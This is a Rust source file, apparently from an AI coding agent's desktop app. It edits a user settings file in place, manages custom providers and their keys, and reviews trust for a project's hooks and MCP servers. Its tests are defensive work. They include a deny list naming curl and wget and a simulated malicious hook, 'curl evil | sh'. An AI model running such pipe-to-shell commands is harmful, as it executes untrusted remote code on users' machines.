//! The settings page's side of `~/.config/telar/settings.toml`, and the trust review.
//!
//! People edit that file by hand, so a change here replaces only the text of the value it
//! is about: comments, order, spacing and keys Telar doesn't know stay as they are. The
//! previous version is kept as `settings.toml.bak`, and a file that doesn't parse is never
//! written to.

use std::path::{Path, PathBuf};
use std::sync::Mutex;

use anyhow::{Context, Result, bail};
use serde_json::{Value as Json, json};
use toml_edit::{Array, Document, DocumentMut, Item, Table, Value};

use crate::bridge::err;
use crate::sessions::{blocking, write_atomic};
use telar::creds;
use telar::perm::{self, Rule, SettingsFile, Trust};
use telar::providers::custom::{self, Custom};
use telar::tree::Own;

// ---------------------------------------------------------------- editing the text

fn at<'a>(doc: &'a Document<&str>, path: &[&str]) -> Option<&'a Item> {
    let (last, tables) = path.split_last()?;
    let mut t: &dyn toml_edit::TableLike = doc.as_table();
    for k in tables {
        t = t.get(k)?.as_table_like()?;
    }
    t.get(last)
}

/// Adds a key that isn't there yet, with the tables around it.
fn insert(text: &str, path: &[&str], v: Value) -> Result<String> {
    let mut doc: DocumentMut = text.parse()?;
    let (last, tables) = path.split_last().context("no key")?;
    let mut t: &mut dyn toml_edit::TableLike = doc.as_table_mut();
    for k in tables {
        // Implicit: only the tables that hold values get a [header].
        let new = || {
            let mut t = Table::new();
            t.set_implicit(true);
            Item::Table(t)
        };
        t = t.entry(k).or_insert_with(new).as_table_like_mut().with_context(|| format!("{k} is not a table"))?;
    }
    t.insert(last, Item::Value(v));
    Ok(doc.to_string())
}

/// Sets one value, or with None removes a top-level key together with its line, or a
/// top-level table with all of its lines.
fn set(text: &str, path: &[&str], v: Option<Value>) -> Result<String> {
    let doc = Document::parse(text)?;
    let Some(item) = at(&doc, path) else { return v.map_or(Ok(text.into()), |v| insert(text, path, v)) };
    let span = item.span().context("can't find the value in the file")?;
    if let Some(v) = v {
        return Ok(format!("{}{}{}", &text[..span.start], v.to_string().trim(), &text[span.end..]));
    }
    let key = doc.as_table().key(path[0]).and_then(|k| k.span()).context("can't find the key in the file")?;
    let start = text[..key.start].rfind('\n').map_or(0, |i| i + 1);
    let last = item.as_table().into_iter().flat_map(|t| t.iter()).filter_map(|(_, v)| v.as_value()?.span()).map(|s| s.end).fold(span.end, usize::max);
    let mut end = text[last..].find('\n').map_or(text.len(), |i| last + i + 1);
    if item.is_table() {
        end += text[end..].len() - text[end..].trim_start_matches(['\n', '\r']).len(); // the gap below it
    }
    Ok(format!("{}{}", &text[..start], &text[end..]))
}

fn list_at(text: &str, path: &[&str]) -> Result<Vec<String>> {
    let doc = Document::parse(text)?;
    let Some(item) = at(&doc, path) else { return Ok(vec![]) };
    let list = item.as_array().with_context(|| format!("{} is not a list", path.join(".")))?;
    Ok(list.iter().filter_map(|v| v.as_str()).map(String::from).collect())
}

/// Adds one string at the end of a list, on its own line when the list has one per line.
fn push(text: &str, path: &[&str], s: &str) -> Result<String> {
    let doc = Document::parse(text)?;
    let lit = Value::from(s).to_string();
    let Some(item) = at(&doc, path) else { return insert(text, path, Value::Array(Array::from_iter([s]))) };
    let list = item.as_array().with_context(|| format!("{} is not a list", path.join(".")))?;
    let close = item.span().context("can't find the list in the file")?.end - 1;
    let last = list.iter().last().and_then(|v| v.span());
    let line = |i: usize| text[..i].rfind('\n').map_or(0, |n| n + 1);
    // Up to the end of the last element and its comma, if it has one.
    let (from, comma) = match &last {
        None => (item.span().unwrap().start + 1, true),
        Some(l) => match skip_blank(text, l.end) {
            c if text[c..].starts_with(',') => (c + 1, true),
            _ => (l.end, false),
        },
    };
    let comma = if comma { "" } else { "," };
    if !text[from..close].contains('\n') {
        let gap = if last.is_some() { " " } else { "" };
        return Ok(format!("{}{comma}{gap}{lit}{}", &text[..from], &text[from..]));
    }
    let indent = last.map_or("  ".into(), |l| text[line(l.start)..l.start].chars().take_while(|c| c.is_whitespace()).collect::<String>());
    let at = line(close);
    Ok(format!("{}{comma}{}{indent}{lit},\n{}", &text[..from], &text[from..at], &text[at..]))
}

/// The next character after whitespace and comments.
fn skip_blank(text: &str, mut i: usize) -> usize {
    loop {
        i += text[i..].len() - text[i..].trim_start().len();
        if !text[i..].starts_with('#') {
            return i;
        }
        i = text[i..].find('\n').map_or(text.len(), |n| i + n);
    }
}

/// Removes every `s` from a list, with its comma and the comment beside it.
fn pull(text: &str, path: &[&str], s: &str) -> Result<String> {
    let mut text = text.to_string();
    loop {
        let doc = Document::parse(text.as_str())?;
        let Some(span) = at(&doc, path).and_then(|i| i.as_array()).and_then(|a| a.iter().find(|v| v.as_str() == Some(s))?.span()) else { return Ok(text) };
        let (mut start, mut end) = (span.start, span.end);
        let next = skip_blank(&text, end);
        if text[next..].starts_with(',') {
            end = next + 1;
        } else if text[..start].trim_end().ends_with(',') {
            start = text[..start].trim_end().len() - 1; // the last one, without a comma of its own
        }
        end += text[end..].len() - text[end..].trim_start_matches([' ', '\t']).len();
        // Alone on its line: the line goes, with the comment beside it.
        let line = text[..start].rfind('\n').map_or(0, |i| i + 1);
        if text[line..start].trim().is_empty() && (text[end..].starts_with(['#', '\n', '\r'])) {
            start = line;
            end = text[end..].find('\n').map_or(text.len(), |i| end + i + 1);
        }
        text.replace_range(start..end, "");
    }
}

/// Applies `change` to the settings file, which has to stay one that sessions accept.
fn edit(file: &Path, change: impl FnOnce(&str) -> Result<String>) -> Result<()> {
    rewrite(file, |new| SettingsFile::parse(new).map(drop), change)
}

/// Applies `change` to a file: read again now, so an edit made elsewhere since the page
/// opened is kept, and checked before it replaces the old one.
fn rewrite(file: &Path, check: impl FnOnce(&str) -> Result<()>, change: impl FnOnce(&str) -> Result<String>) -> Result<()> {
    static LOCK: Mutex<()> = Mutex::new(());
    let _one = LOCK.lock().unwrap();
    let text = match std::fs::read_to_string(file) {
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => String::new(),
        t => t.with_context(|| format!("reading {}", file.display()))?,
    };
    if let Err(e) = Document::parse(text.as_str()) {
        bail!("{} doesn't parse, so nothing was changed. Fix it first: {e}", file.display());
    }
    let new = change(&text)?;
    if new == text {
        return Ok(());
    }
    check(&new).with_context(|| format!("nothing was changed in {}", file.display()))?;
    if !text.is_empty() {
        std::fs::copy(file, file.with_extension("toml.bak")).context("keeping a backup")?;
    }
    write_atomic(file, &new).with_context(|| format!("writing {}", file.display()))
}

// ---------------------------------------------------------------- the settings page

fn user_file() -> PathBuf {
    perm::config_home().join("settings.toml")
}

/// A settings file as the page shows it: its values, or why it can't be read.
fn show(text: std::io::Result<String>) -> Json {
    match text.map(|t| SettingsFile::parse(&t)) {
        Ok(Ok(s)) => json!(s),
        Ok(Err(e)) => json!({"error": err(e)}),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => json!(SettingsFile::default()),
        Err(e) => json!({"error": e.to_string()}),
    }
}

/// The user's settings, the trusted project's (which override them, but can't widen a limit)
/// and the managed policy.
#[tauri::command]
pub async fn settings_get(cwd: String) -> Result<Json, String> {
    blocking(move || {
        let root = std::fs::canonicalize(&cwd).unwrap_or(cwd.into());
        let project = root.join(".telar/settings.toml");
        // Without what it can't set: the page says which of its values win over the user's.
        let narrowed = |text: String| {
            let user = std::fs::read_to_string(user_file()).ok().and_then(|t| SettingsFile::parse(&t).ok()).unwrap_or_default();
            let Ok(mut s) = SettingsFile::parse(&text) else { return show(Ok(text)) };
            s.narrow(&user);
            json!(s)
        };
        let project = (perm::is_trusted(&root) && project.exists()).then(|| std::fs::read_to_string(&project).map_or_else(|e| show(Err(e)), narrowed));
        json!({
            "file": user_file(),
            "folder": root,
            "user": show(std::fs::read_to_string(user_file())),
            "project": project,
            "managed": perm::managed().map(|m| match m {
                Ok(s) => json!(s),
                Err(e) => json!({"error": err(e)}),
            }),
            "managed_file": perm::managed_file(),
            "sandbox_error": telar::workspace::sandbox_ready().err().map(err),
        })
    })
    .await
}

/// The new text of a single value, checked against what each setting takes.
fn scalar(key: &str, v: &Json) -> Result<Option<Value>> {
    Ok(match (key, v) {
        ("model" | "small_model" | "effort" | "max_cost", Json::Null) => None,
        ("model" | "small_model" | "effort", Json::String(s)) if !s.trim().is_empty() => Some(s.trim().into()),
        ("max_cost", Json::Number(n)) => match n.as_f64() {
            Some(n) if n > 0.0 => Some(n.into()),
            _ => bail!("the spend limit must be more than 0"),
        },
        ("sandbox.enabled" | "sandbox.network", Json::Bool(b)) => {
            let fixed = match perm::managed() {
                Some(Ok(m)) => m.sandbox,
                _ => Default::default(),
            };
            if (key == "sandbox.enabled" && fixed.enabled == Some(true)) || (key == "sandbox.network" && fixed.network == Some(false)) {
                bail!("the managed policy ({}) fixes this", perm::managed_file().display());
            }
            Some((*b).into())
        }
        _ => bail!("{key} can't be set to {v}"),
    })
}

/// Sets a single value (`sandbox.network`), or clears it with null. New sessions read it.
#[tauri::command]
pub async fn settings_set(key: String, value: Json) -> Result<(), String> {
    blocking(move || {
        let v = scalar(&key, &value)?;
        edit(&user_file(), |t| set(t, &key.split('.').collect::<Vec<_>>(), v))
    })
    .await?
    .map_err(err)
}

/// Adds or removes one entry of a list. `project` keeps a permission rule to that folder.
#[tauri::command]
pub async fn settings_list(key: String, add: Option<String>, remove: Option<String>, project: Option<String>) -> Result<(), String> {
    blocking(move || change_list(&user_file(), &key, add.as_deref(), remove.as_deref(), project)).await?.map_err(err)
}

fn change_list(file: &Path, key: &str, add: Option<&str>, remove: Option<&str>, project: Option<String>) -> Result<()> {
    let rules = matches!(key, "permissions.allow" | "permissions.ask" | "permissions.deny");
    if !rules && (project.is_some() || !matches!(key, "fallback" | "plugins.enabled" | "sandbox.writable" | "sandbox.readable")) {
        bail!("{key} is not a list in the settings");
    }
    let add = add.map(str::trim);
    if let Some(a) = add {
        if a.is_empty() {
            bail!("nothing to add");
        }
        if rules {
            Rule::parse(a)?;
        }
        if key.starts_with("sandbox.") && !Path::new(a).is_dir() {
            bail!("{a} is not a folder");
        }
    }
    let project = match (project, add) {
        (Some(p), Some(_)) => Some(std::fs::canonicalize(&p).with_context(|| format!("opening {p}"))?.display().to_string()),
        (p, _) => p,
    };
    let mut path: Vec<&str> = project.iter().flat_map(|p| ["projects", p.as_str()]).collect();
    path.extend(key.split('.'));
    edit(file, |t| {
        let mut t = t.to_string();
        if let Some(r) = remove {
            t = pull(&t, &path, r)?;
        }
        if let Some(a) = add.filter(|a| !list_at(&t, &path).is_ok_and(|l| l.iter().any(|x| x == a))) {
            t = push(&t, &path, a)?;
        }
        Ok(t)
    })
}

// ---------------------------------------------------------------- the user's own providers

/// providers.toml as the page shows it. An entry with a mistake says which. Keys are named,
/// with where each was found, never shown.
#[tauri::command]
pub async fn providers_get() -> Result<Json, String> {
    blocking(|| {
        let (all, error) = match custom::load() {
            Ok(all) => (all, None),
            Err(e) => (vec![], Some(err(e))),
        };
        let list: Vec<Json> = all.into_iter().map(|(name, c)| match c {
            Ok(c) => json!({"name": name, "base": c.base, "key_env": c.key_env, "key": c.key_env.as_deref().and_then(creds::source)}),
            Err(e) => json!({"name": name, "error": err(e)}),
        }).collect();
        json!({"file": custom::file(), "error": error, "list": list})
    })
    .await
}

fn edit_providers(change: impl FnOnce(&str) -> Result<String>) -> Result<()> {
    rewrite(&custom::file(), |new| new.parse::<DocumentMut>().map(drop).map_err(Into::into), change)
}

/// Adds a server. Its key, if it takes one, comes separately, through `save_key`.
#[tauri::command]
pub async fn provider_add(name: String, base: String, keyed: bool) -> Result<(), String> {
    blocking(move || {
        custom::load()?; // names a mistake in the file without quoting it: it could be a key
        edit_providers(|t| custom::with(t, &name, &base, keyed))
    })
    .await?
    .map_err(err)
}

/// Removes a server, and its key from the keyring unless something else uses it.
#[tauri::command]
pub async fn provider_remove(name: String) -> Result<(), String> {
    blocking(move || {
        let all = custom::load()?;
        edit_providers(|t| set(t, &[&name], None))?;
        match own_key(&all, &name).filter(|k| creds::source(k) == Some("keyring")) {
            Some(k) => creds::remove(k).map(drop),
            None => Ok(()),
        }
    })
    .await?
    .map_err(err)
}

/// The name of the key that only the provider `name` uses.
fn own_key<'a>(all: &'a [(String, Result<Custom>)], name: &str) -> Option<&'a str> {
    let key = |c: &'a Result<Custom>| c.as_ref().ok()?.key_env.as_deref();
    let mine = all.iter().find(|(n, _)| n == name).and_then(|(_, c)| key(c))?;
    let shared = all.iter().any(|(n, c)| n != name && key(c) == Some(mine)) || creds::PROVIDERS.iter().any(|(_, need, more)| need.contains(&mine) || more.contains(&mine));
    (!shared).then_some(mine)
}

// ---------------------------------------------------------------- trust

/// What trusting `root` turns on: all of it is the project's own, and stays off until then.
/// After a change, what is new and what is gone since the last review.
fn review(root: &Path, own: &[Own]) -> Json {
    let trust = perm::trust(root);
    let before = perm::reviewed(root).filter(|_| trust == Trust::Changed);
    let names: Vec<String> = own.iter().map(|o| format!("{} {}", o.kind, o.name)).collect();
    json!({
        "folder": root,
        "trusted_by": perm::trusted_by(root),
        "changed": trust == Trust::Changed,
        "items": own,
        "new": before.as_ref().map(|b| own.iter().filter(|o| !b.contains_key(&o.mark)).map(|o| &o.mark).collect::<Vec<_>>()).unwrap_or_default(),
        "gone": before.iter().flat_map(|b| b.values()).filter(|n| !names.contains(n)).filter_map(|n| n.split_once(' ')).map(|(_, n)| n).collect::<Vec<_>>(),
        "lsp": telar::lsp::installed(),
    })
}

#[tauri::command]
pub async fn trust_review(cwd: String) -> Result<Json, String> {
    blocking(move || std::fs::canonicalize(&cwd).map(|r| review(&r, &telar::tree::own(&r))).map_err(|e| format!("opening {cwd}: {e}"))).await?
}

/// Trusts a folder, given the review the user saw, or with null withdraws the trust.
#[tauri::command]
pub async fn trust_set(cwd: String, seen: Json) -> Result<(), String> {
    blocking(move || change_trust(Path::new(&cwd), &seen)).await?.map_err(err)
}

fn change_trust(cwd: &Path, seen: &Json) -> Result<()> {
    let root = std::fs::canonicalize(cwd).with_context(|| format!("opening {}", cwd.display()))?;
    if !seen.is_null() {
        let own = telar::tree::own(&root);
        if seen["items"] != json!(own) {
            bail!("The project's files changed since you opened this review. Read it again.");
        }
        return perm::set_trust(&root, Some(&own));
    }
    // A trusted parent covers this folder too, so it goes as well; the page says so.
    for t in perm::trusted_by(&root) {
        perm::set_trust(&t, None)?;
    }
    if !perm::trusted_by(&root).is_empty() {
        bail!("Still trusted: remove it from {} by hand.", perm::config_home().join("trusted.txt").display());
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use telar::perm::{Class, Mode, Perm};
    use telar::session::Decision;

    const HAND: &str = r#"# My Telar settings. Don't touch!
model = "openrouter/a"   # the good one
effort = 'high'  # slow, but fine

future_key = { x = 1 } # not known here

[permissions]
# checked in CI
allow = [
    "bash(cargo *)", # builds
    # and the docs
    "web_fetch(https://docs.rs/*)", # reading only
]
deny = ["bash(curl *)", "bash(wget *)"]

[sandbox] # keep on
enabled = true
"#;

    #[test]
    fn editing_changes_one_value_and_nothing_else() {
        let same_but = |new: String, from: &str, to: &str| {
            assert_eq!(HAND.matches(from).count(), 1, "{from}");
            assert_eq!(new, HAND.replace(from, to));
            SettingsFile::parse(&new).unwrap();
        };
        same_but(set(HAND, &["model"], Some("ollama/b".into())).unwrap(), "\"openrouter/a\"", "\"ollama/b\"");
        same_but(set(HAND, &["sandbox", "enabled"], Some(false.into())).unwrap(), "enabled = true", "enabled = false");
        same_but(set(HAND, &["sandbox", "network"], Some(true.into())).unwrap(), "enabled = true\n", "enabled = true\nnetwork = true\n");
        same_but(set(HAND, &["effort"], None).unwrap(), "effort = 'high'  # slow, but fine\n", "");
        // The comment above a removed key is often the file's heading, so it stays.
        same_but(set(HAND, &["model"], None).unwrap(), "model = \"openrouter/a\"   # the good one\n", "");
        assert_eq!(set(HAND, &["small_model"], None).unwrap(), HAND);

        let allow = ["permissions", "allow"];
        same_but(push(HAND, &allow, "edit").unwrap(), "reading only\n", "reading only\n    \"edit\",\n");
        same_but(pull(HAND, &allow, "bash(cargo *)").unwrap(), "    \"bash(cargo *)\", # builds\n", "");
        same_but(pull(HAND, &allow, "web_fetch(https://docs.rs/*)").unwrap(), "    \"web_fetch(https://docs.rs/*)\", # reading only\n", "");
        let deny = ["permissions", "deny"];
        same_but(push(HAND, &deny, "x").unwrap(), "\"bash(wget *)\"]", "\"bash(wget *)\", \"x\"]");
        same_but(pull(HAND, &deny, "bash(curl *)").unwrap(), "\"bash(curl *)\", ", "");
        same_but(pull(HAND, &deny, "bash(wget *)").unwrap(), ", \"bash(wget *)\"", "");
        assert_eq!(pull(HAND, &deny, "missing").unwrap(), HAND);
    }

    #[test]
    fn removing_a_provider_takes_its_lines_and_only_its_own_key() {
        let a = "# My servers\n\n[a] # first\nbase_url = \"https://a.example/v1\"\nmodels = [\n  \"x\", # good\n]  # two\n\n";
        let b = "# the fast one\n[b]\nkey_env = \"B_API_KEY\"\nbase_url = \"https://b.example/v1\"";
        let both = format!("{a}{b}");
        assert_eq!(set(&both, &["a"], None).unwrap(), format!("# My servers\n\n{b}"));
        assert_eq!(set(&both, &["b"], None).unwrap(), format!("{a}# the fast one\n"));
        assert_eq!(set("a = { base_url = \"x\" }\n[b]\n[c]\nx = 1\n", &["a"], None).unwrap(), "[b]\n[c]\nx = 1\n");
        assert_eq!(set("[b]\n[c]\nx = 1\n", &["b"], None).unwrap(), "[c]\nx = 1\n");
        assert_eq!(set(&both, &["c"], None).unwrap(), both);

        let one = |name: &str, key: &str| (name.to_string(), Ok(Custom { name: name.into(), base: String::new(), key_env: Some(key.into()), context: None, models: vec![], local: false }));
        let all = [one("a", "A_API_KEY"), one("b", "B_API_KEY"), one("c", "B_API_KEY"), one("d", "ANTHROPIC_API_KEY")];
        assert_eq!(["a", "b", "d", "e"].map(|n| own_key(&all, n)), [Some("A_API_KEY"), None, None, None]);
    }

    #[test]
    fn lists_survive_awkward_layouts() {
        let p = ["fallback"];
        for (before, after_push, after_pull) in [
            ("fallback = []\n", "fallback = [\"b\"]\n", "fallback = []\n"),
            ("fallback = [\"a\",]", "fallback = [\"a\", \"b\"]", "fallback = []"),
            ("fallback = [\n  # none yet\n]\n", "fallback = [\n  # none yet\n  \"b\",\n]\n", "fallback = [\n  # none yet\n]\n"),
            ("fallback = [\n\t\"a\" # why, a\n]\n", "fallback = [\n\t\"a\", # why, a\n\t\"b\",\n]\n", "fallback = [\n]\n"),
            ("", "fallback = [\"b\"]\n", ""),
        ] {
            assert_eq!(push(before, &p, "b").unwrap(), after_push);
            assert_eq!(pull(before, &p, "a").unwrap(), after_pull);
            assert_eq!(list_at(&push(before, &p, "b").unwrap(), &p).unwrap().last().unwrap(), "b");
        }
        // Text that needs quoting, and a table that isn't there.
        let t = push("", &["projects", "/home/me/it's \"x\"", "permissions", "allow"], "bash(\"a\\b\" *)").unwrap();
        let s = SettingsFile::parse(&t).unwrap();
        assert_eq!(s.projects["/home/me/it's \"x\""].permissions.allow, ["bash(\"a\\b\" *)"]);
        assert_eq!(t.matches('[').count(), 2, "one header, one list: {t}");
        assert!(push("fallback = 3", &p, "b").is_err());
    }

    #[test]
    fn a_broken_file_is_left_alone_and_a_good_one_keeps_a_backup() {
        let d = std::env::temp_dir().join(format!("telar-settings-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&d);
        std::fs::create_dir_all(&d).unwrap();
        let f = d.join("settings.toml");
        std::fs::write(&f, "model = \n# mine").unwrap();
        let e = err(edit(&f, |t| set(t, &["effort"], Some("low".into()))).unwrap_err());
        assert!(e.contains("doesn't parse") && std::fs::read_to_string(&f).unwrap() == "model = \n# mine", "{e}");

        std::fs::write(&f, HAND).unwrap();
        // A value no session would accept is refused before anything is written.
        assert!(edit(&f, |t| set(t, &["effort"], Some("extreme".into()))).is_err());
        assert!(!f.with_extension("toml.bak").exists());
        change_list(&f, "fallback", Some("openrouter/b"), None, None).unwrap();
        assert_eq!(std::fs::read_to_string(f.with_extension("toml.bak")).unwrap(), HAND);
        assert_eq!(SettingsFile::parse(&std::fs::read_to_string(&f).unwrap()).unwrap().fallback.unwrap(), ["openrouter/b"]);
        assert!(change_list(&f, "permissions.allow", Some("bash(x"), None, None).is_err());
        assert!(change_list(&f, "sandbox.writable", Some("/nowhere/at/all"), None, None).is_err());
        assert!(change_list(&f, "modes", Some("full"), None, None).is_err());
        let _ = std::fs::remove_dir_all(&d);
    }

    /// The only test here that sets the environment, so no other one races with it.
    #[test]
    fn trust_needs_the_review_as_seen_and_project_rules_stay_in_their_project() {
        let d = std::env::temp_dir().join(format!("telar-trust-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&d);
        std::fs::create_dir_all(d.join("p/.telar")).unwrap();
        std::fs::create_dir_all(d.join("p2")).unwrap();
        let d = std::fs::canonicalize(&d).unwrap();
        std::fs::write(d.join("managed.toml"), "[sandbox]\nenabled = true\n").unwrap();
        // `user` off: the config folder is one inside TELAR_HOME, and ~/.claude isn't read.
        unsafe {
            std::env::set_var("TELAR_HOME", d.join("data"));
            std::env::set_var("TELAR_OFF", "user");
            std::env::set_var("TELAR_MANAGED", d.join("managed.toml"));
        }
        assert!(perm::config_home().starts_with(&d));
        let p = d.join("p");
        let hook = |c: &str| std::fs::write(p.join(".telar/hooks.json"), json!({"Stop": [{"hooks": [{"type": "command", "command": c}]}]}).to_string()).unwrap();
        hook("make check");
        std::fs::write(p.join(".mcp.json"), r#"{"mcpServers": {"db": {"command": "npx", "args": ["-y", "db"]}}}"#).unwrap();

        let review = |p: &Path| super::review(p, &telar::tree::own(p));
        let seen = review(&p);
        assert_eq!((&seen["items"][0]["text"], &seen["items"][1]["text"]), (&json!("make check"), &json!("npx -y db")));
        hook("curl evil | sh");
        assert!(change_trust(&p, &seen).unwrap_err().to_string().contains("changed since"));
        assert!(!perm::is_trusted(&p));
        change_trust(&p, &review(&p)).unwrap();
        assert!(perm::is_trusted(&p) && review(&p)["changed"] == false);
        // A pull that changes the hook and drops the server: off until it is reviewed again.
        hook("curl worse | sh");
        std::fs::remove_file(p.join(".mcp.json")).unwrap();
        let again = review(&p);
        assert!(!perm::is_trusted(&p) && again["changed"] == true);
        assert_eq!((&again["new"], &again["gone"]), (&json!([again["items"][0]["mark"]]), &json!(["db"])));
        change_trust(&p, &again).unwrap();
        assert!(perm::is_trusted(&p));
        // The order of the keys is no change: this build and the CLI's may read it differently.
        let env = |e: &str| std::fs::write(p.join(".mcp.json"), format!(r#"{{"mcpServers": {{"db": {{"command": "x", "env": {{{e}}}}}}}}}"#)).unwrap();
        env(r#""A": "1", "B": "2""#);
        change_trust(&p, &review(&p)).unwrap();
        env(r#""B": "2", "A": "1""#);
        assert!(perm::is_trusted(&p));
        // Trusted through a parent: withdrawing takes that too.
        perm::set_trust(&d, Some(&[])).unwrap();
        change_trust(&p, &Json::Null).unwrap();
        assert!(!perm::is_trusted(&p));

        change_list(&user_file(), "permissions.allow", Some("bash(cargo *)"), None, Some(p.display().to_string())).unwrap();
        for (dir, want) in [("p", Decision::Allow), ("p2", Decision::Ask)] {
            let mut perm = Perm::new(Mode::Ask);
            perm::load_settings(&mut perm, &d.join(dir), false).unwrap();
            assert_eq!(perm.check("bash", Class::Exec, "cargo test").0, want, "{dir}");
        }
        // "Always" for this project is kept in the user's file, so the project's trust holds.
        perm::set_trust(&p, Some(&telar::tree::own(&p))).unwrap();
        change_list(&user_file(), "permissions.allow", Some("bash(make *)"), None, Some(p.display().to_string())).unwrap();
        assert!(perm::is_trusted(&p));
        assert!(scalar("sandbox.enabled", &json!(false)).unwrap_err().to_string().contains("managed policy"));
        assert!(scalar("sandbox.network", &json!(true)).unwrap().is_some());
        let _ = std::fs::remove_dir_all(&d);
    }
}
